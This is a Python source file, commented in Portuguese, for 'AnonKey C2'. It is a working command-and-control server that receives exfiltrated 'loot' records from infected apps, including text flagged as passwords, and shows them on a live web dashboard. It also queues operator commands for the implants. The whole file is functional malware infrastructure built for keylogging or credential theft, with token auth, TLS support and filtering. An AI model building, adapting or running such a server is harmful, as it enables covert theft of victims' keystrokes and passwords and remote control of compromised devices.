#!/usr/bin/env python3
# [MAHI68] c2.py — servidor de coleta do AnonKey (so Python stdlib; Windows, Linux, Termux)
#
# Uso:
#   python3 c2.py --port 8080 --token TROQUE --data anonkey-data
#   py c2.py --port 8080 --token TROQUE          (Windows)
#
# Rotas:
#   GET  /                 painel HTML (auto-atualiza a cada 5 s)
#   GET  /health           {"ok":true}
#   POST /ingest           corpo JSON (objeto ou lista), header Authorization: Bearer <token>
#   GET  /loot?token=..&n=200&q=texto    ultimas N linhas (q = filtro contendo texto)
#   GET  /cmd?token=..&action=...        grava comando em commands.jsonl e lista os ultimos 100
#   GET  /api/stats?token=..             contagens por app/kind
#
# Grava em <data>/loot.jsonl e <data>/commands.jsonl (uma linha JSON por registro).
import argparse
import html
import http.server
import json
import os
import secrets
import socketserver
import ssl
import sys
import threading
import time
from urllib.parse import urlparse, parse_qs

TOKEN = "TROQUE"
DATA_DIR = "anonkey-data"
LOOT = ""
CMDS = ""
LOCK = threading.Lock()


def append_lines(path, lines):
    with LOCK:
        with open(path, "a", encoding="utf-8", newline="\n") as f:
            for line in lines:
                f.write(line + "\n")


def read_loot(n=200, q=""):
    lines = []
    if not os.path.exists(LOOT):
        return lines
    qlow = (q or "").lower()
    with open(LOOT, encoding="utf-8", errors="replace") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            if qlow and qlow not in line.lower():
                continue
            lines.append(line)
    if n > 0:
        lines = lines[-n:]
    return lines


def read_cmds(n=100):
    lines = []
    if not os.path.exists(CMDS):
        return lines
    with open(CMDS, encoding="utf-8", errors="replace") as f:
        lines = [l.rstrip("\n") for l in f if l.strip()][-n:]
    return lines


def stats():
    by_app = {}
    by_kind = {}
    total = 0
    for line in read_loot(0):
        total += 1
        try:
            o = json.loads(line)
        except Exception:
            continue
        app = str(o.get("app", "?"))
        kind = str(o.get("kind", "?"))
        by_app[app] = by_app.get(app, 0) + 1
        by_kind[kind] = by_kind.get(kind, 0) + 1
    return {"total": total, "by_app": by_app, "by_kind": by_kind}


DASHBOARD = """<!doctype html>
<html lang="pt-BR">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>AnonKey — C2</title>
<style>
  :root { color-scheme: dark; }
  * { box-sizing: border-box; }
  body { margin: 0; font: 14px/1.45 -apple-system, "Segoe UI", Roboto, sans-serif;
         background: #0d1016; color: #dfe6f0; }
  header { display: flex; gap: 12px; align-items: center; padding: 14px 18px;
           border-bottom: 1px solid #1d2430; position: sticky; top: 0; background: #0d1016ee; backdrop-filter: blur(8px); }
  h1 { margin: 0; font-size: 16px; letter-spacing: .5px; }
  h1 span { color: #6ce3b0; }
  input, button { font: inherit; color: inherit; background: #151b25; border: 1px solid #263040;
                  border-radius: 9px; padding: 8px 11px; outline: none; }
  input:focus { border-color: #6ce3b0; }
  button { cursor: pointer; }
  button:hover { border-color: #6ce3b0; }
  .wrap { padding: 16px 18px 40px; max-width: 1280px; margin: 0 auto; }
  .cards { display: flex; gap: 10px; flex-wrap: wrap; margin-bottom: 14px; }
  .card { background: #121822; border: 1px solid #1d2430; border-radius: 12px; padding: 10px 14px; min-width: 150px; }
  .card b { display: block; font-size: 20px; color: #6ce3b0; }
  .card small { color: #8591a6; }
  table { width: 100%; border-collapse: collapse; background: #10161f; border-radius: 12px; overflow: hidden; }
  th, td { padding: 9px 11px; text-align: left; vertical-align: top; border-bottom: 1px solid #1a2230; }
  th { background: #141c27; color: #9fb0c6; font-weight: 600; font-size: 12px; text-transform: uppercase; letter-spacing: .6px; }
  td.txt { white-space: pre-wrap; word-break: break-word; min-width: 240px; }
  tr:hover td { background: #131b26; }
  .tag { display: inline-block; padding: 1px 7px; border-radius: 999px; background: #1a2636; color: #a9c4e6; font-size: 12px; }
  .sec { color: #ffb166; }
  .empty { text-align: center; color: #6c7789; padding: 28px !important; }
  .bar { display: flex; gap: 8px; flex-wrap: wrap; margin-bottom: 12px; }
  .bar input { flex: 1 1 240px; }
</style>
</head>
<body>
<header>
  <h1>AnonKey <span>· C2</span></h1>
  <span id="status" style="color:#8591a6;font-size:12px">carregando…</span>
</header>
<div class="wrap">
  <div class="cards" id="cards"></div>
  <div class="bar">
    <input id="q" placeholder="filtrar texto (app, kind, texto) — Enter para buscar">
    <button onclick="buscar()">Buscar</button>
    <button onclick="limpar()">Limpar filtro</button>
  </div>
  <table>
    <thead><tr>
      <th>ts</th><th>app</th><th>kind</th><th>campo</th><th>texto</th>
    </tr></thead>
    <tbody id="tb"><tr><td colspan="5" class="empty">sem dados ainda</td></tr></tbody>
  </table>
</div>
<script>
let q = "";
const TOKEN = new URLSearchParams(location.search).get("token") || "";
function esc(s) {
  return String(s == null ? "" : s).replace(/[&<>"']/g, c => ({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c]));
}
function buscar() { q = document.getElementById("q").value.trim(); carregar(); }
function limpar() { document.getElementById("q").value = ""; q = ""; carregar(); }
async function carregar() {
  try {
    const u = "/loot?n=300&token=" + encodeURIComponent(TOKEN) + "&q=" + encodeURIComponent(q);
    const r = await fetch(u);
    const j = await r.json();
    const tb = document.getElementById("tb");
    const rows = (j.loot || []).map(l => { try { return JSON.parse(l); } catch (e) { return null; } }).filter(Boolean);
    if (!rows.length) {
      tb.innerHTML = '<tr><td colspan="5" class="empty">' + (q ? 'nada para "' + esc(q) + '"' : 'sem dados ainda') + '</td></tr>';
    } else {
      tb.innerHTML = rows.reverse().map(o => {
        const field = o.secure ? '<span class="sec">senha</span>' : esc(o.cls || o.dev || o.src || "");
        return "<tr><td>" + esc(o.ts || o._rx || "") + '</td><td><span class="tag">' + esc(o.app || "?") +
          "</span></td><td>" + esc(o.kind || "") + "</td><td>" + field +
          '</td><td class="txt">' + esc(o.text || "") + "</td></tr>";
      }).join("");
    }
    document.getElementById("status").textContent =
      "atualizado " + new Date().toLocaleTimeString() + " · " + rows.length + " linha(s)";
  } catch (e) {
    document.getElementById("status").textContent = "erro: " + e;
  }
}
async function cards() {
  try {
    const r = await fetch("/api/stats?token=" + encodeURIComponent(TOKEN));
    const j = await r.json();
    let h = '<div class="card"><b>' + j.total + '</b><small>total de registros</small></div>';
    Object.keys(j.by_app).sort().slice(-6).forEach(a => {
      h += '<div class="card"><b>' + j.by_app[a] + '</b><small>' + esc(a) + '</small></div>';
    });
    document.getElementById("cards").innerHTML = h;
  } catch (e) {}
}
carregar(); cards();
setInterval(() => { carregar(); cards(); }, 5000);
document.getElementById("q").addEventListener("keydown", e => { if (e.key === "Enter") buscar(); });
</script>
</body>
</html>
"""


class Handler(http.server.BaseHTTPRequestHandler):
    server_version = "anonkey-c2/1.1"

    def _json(self, code, obj):
        data = json.dumps(obj, ensure_ascii=False).encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "application/json; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def _html(self, code, text):
        data = text.encode("utf-8")
        self.send_response(code)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(data)

    def _auth(self):
        if self.headers.get("Authorization", "") == "Bearer " + TOKEN:
            return True
        q = parse_qs(urlparse(self.path).query)
        return (q.get("token") or [""])[0] == TOKEN

    def do_GET(self):
        u = urlparse(self.path)
        q = parse_qs(u.query)
        if u.path in ("/", "/index.html"):
            return self._html(200, DASHBOARD)
        if u.path == "/health":
            return self._json(200, {"ok": True, "t": int(time.time())})
        if u.path == "/loot":
            if not self._auth():
                return self._json(401, {"ok": False, "erro": "unauthorized"})
            try:
                n = int((q.get("n") or ["200"])[0])
            except ValueError:
                n = 200
            n = max(1, min(5000, n))
            f = (q.get("q") or [""])[0][:200]
            lines = read_loot(n, f)
            return self._json(200, {"ok": True, "count": len(lines), "loot": lines})
        if u.path == "/api/stats":
            if not self._auth():
                return self._json(401, {"ok": False, "erro": "unauthorized"})
            return self._json(200, stats())
        if u.path == "/cmd":
            if not self._auth():
                return self._json(401, {"ok": False, "erro": "unauthorized"})
            action = (q.get("action") or [""])[0][:500]
            if action:
                append_lines(CMDS, [json.dumps({"action": action, "ts": int(time.time())})])
            return self._json(200, {"ok": True, "commands": read_cmds(100)})
        return self._json(404, {"ok": False, "erro": "not found"})

    def do_POST(self):
        if urlparse(self.path).path != "/ingest":
            return self._json(404, {"ok": False, "erro": "not found"})
        if not self._auth():
            return self._json(401, {"ok": False, "erro": "unauthorized"})
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0 or length > 4 * 1024 * 1024:
            return self._json(400, {"ok": False, "erro": "bad length"})
        raw = self.rfile.read(length)
        try:
            obj = json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            return self._json(400, {"ok": False, "erro": "bad json"})
        recs = obj if isinstance(obj, list) else [obj]
        out = []
        for r in recs:
            if not isinstance(r, dict):
                continue
            r["_rx"] = int(time.time() * 1000)
            r.setdefault("_addr", self.client_address[0])
            out.append(json.dumps(r, ensure_ascii=False))
        if not out:
            return self._json(400, {"ok": False, "erro": "empty"})
        append_lines(LOOT, out)
        return self._json(200, {"ok": True, "saved": len(out)})

    def log_message(self, fmt, *args):
        sys.stderr.write("[c2] " + (fmt % args) + "\n")


class Server(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def main():
    global TOKEN, DATA_DIR, LOOT, CMDS
    ap = argparse.ArgumentParser(description="AnonKey C2 (stdlib)")
    ap.add_argument("--host", default="0.0.0.0")
    ap.add_argument("--port", type=int, default=8080)
    ap.add_argument("--token", default="")
    ap.add_argument("--data", default=DATA_DIR)
    ap.add_argument("--tls-cert", default="")
    ap.add_argument("--tls-key", default="")
    a = ap.parse_args()
    TOKEN = a.token or TOKEN
    if TOKEN == "TROQUE":
        TOKEN = secrets.token_hex(4)
        print("[c2] token gerado: " + TOKEN, flush=True)
    DATA_DIR = os.path.abspath(a.data)
    os.makedirs(DATA_DIR, exist_ok=True)
    LOOT = os.path.join(DATA_DIR, "loot.jsonl")
    CMDS = os.path.join(DATA_DIR, "commands.jsonl")
    srv = Server((a.host, a.port), Handler)
    if a.tls_cert and a.tls_key:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(a.tls_cert, a.tls_key)
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    print("[c2] ouvindo em http%s://%s:%d  data=%s  token=%s" % (
        "s" if a.tls_cert else "", a.host, a.port, DATA_DIR, TOKEN), flush=True)
    print("[c2] painel: http://127.0.0.1:%d/?token=%s" % (a.port, TOKEN), flush=True)
    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
